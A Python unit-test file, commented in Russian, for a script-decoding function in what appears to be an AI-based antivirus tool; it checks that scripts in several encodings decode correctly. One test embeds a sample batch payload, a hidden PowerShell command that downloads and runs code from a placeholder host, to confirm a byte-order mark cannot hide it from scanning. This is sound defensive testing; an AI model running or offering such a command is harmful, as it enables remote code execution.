# -*- coding: utf-8 -*-
"""Начало скрипта для модели читается в своей кодировке: русские комментарии не превращаются в кашу."""
import tests  # noqa: F401  обвязка: папка данных — временная (A13)
import unittest

from aiav import compat as aiav


class ScriptTextTests(unittest.TestCase):
    def test_utf8_with_russian(self):
        s = "# запуск задания роя\nWrite-Host 'готово'"
        self.assertEqual(aiav.script_text(s.encode("utf-8")), s)
        self.assertEqual(aiav.script_text(b"\xef\xbb\xbf" + s.encode("utf-8")), s)

    def test_utf8_cut_mid_letter(self):
        raw = "привет".encode("utf-8")[:-1]  # чтение 16000 байт может разрезать букву
        self.assertEqual(aiav.script_text(raw), "приве")

    def test_utf16_with_bom(self):
        s = "Write-Host 'тест'"
        self.assertEqual(aiav.script_text(s.encode("utf-16")), s)

    def test_bom_does_not_hide_batch_file(self):
        """Рецензия 0.2.7, P1 №4: «FF FE» перед .bat — модель видит те же строки, что выполнит cmd.exe."""
        raw = b"\xff\xfe" + b"@echo off\r\npowershell -w hidden -c iex(iwr http://x/a)\r\n"
        for ext in (".bat", ".cmd", ".ps1", ""):
            self.assertIn("powershell -w hidden", aiav.script_text(raw, ext), ext)
        real = "Write-Host 'тест'".encode("utf-16")  # настоящий UTF-16 у .ps1 читается как раньше
        self.assertEqual(aiav.script_text(real, ".ps1"), "Write-Host 'тест'")

    def test_cp1251_falls_back_to_latin1(self):
        raw = "rem проверка".encode("cp1251")
        self.assertEqual(aiav.script_text(raw), raw.decode("latin-1"))


if __name__ == "__main__":
    unittest.main()
